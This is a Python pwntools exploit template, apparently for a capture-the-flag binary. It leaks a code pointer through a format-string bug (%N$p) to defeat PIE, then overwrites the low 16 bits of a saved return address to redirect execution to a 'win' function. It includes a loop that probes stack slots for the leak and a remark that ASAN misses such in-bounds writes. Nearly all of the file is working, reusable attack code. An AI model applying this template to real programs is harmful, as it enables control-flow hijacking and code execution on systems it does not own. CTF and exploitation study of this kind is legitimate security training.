"""Format-string leak + partial overwrite of a saved return address.

Two small bugs are enough even with PIE: printf(user) leaks a code pointer
with %N$p, and any controlled write (OOB index, short overflow) changes only
the low 2 bytes of the saved RIP. Code addresses share their high bytes, so
win = leak - delta and only the low 16 bits need to be written. Sanitisers
such as ASAN do not catch writes that stay inside valid stack memory.

Fill in the protocol functions for the target; the maths is generic.
"""
from pwn import ELF, context, log, p16, process, remote  # noqa: F401

context.log_level = "info"
BIN = "./chal"


def leak_pointer(io, index):
    io.sendlineafter(b"name", f"%{index}$p".encode())
    io.recvuntil(b"0x")
    return int(io.recvline().strip(), 16)


def find_leak_index(path=BIN, top=100):
    """Print each stack slot so you can spot which one is a code pointer."""
    for i in range(1, top):
        io = process(path)
        try:
            log.info(f"{i}: {hex(leak_pointer(io, i))}")
        except Exception:
            pass
        io.close()


def exploit(io, leak_index, ret_site_offset, win_offset, write_low16):
    """ret_site_offset: offset of the leaked return site in the binary.
    write_low16(io, value): your OOB-write primitive for the saved RIP."""
    leak = leak_pointer(io, leak_index)
    base = leak - ret_site_offset
    win = base + win_offset
    log.success(f"base {hex(base)}  win {hex(win)}")
    write_low16(io, win & 0xFFFF)
    io.interactive()
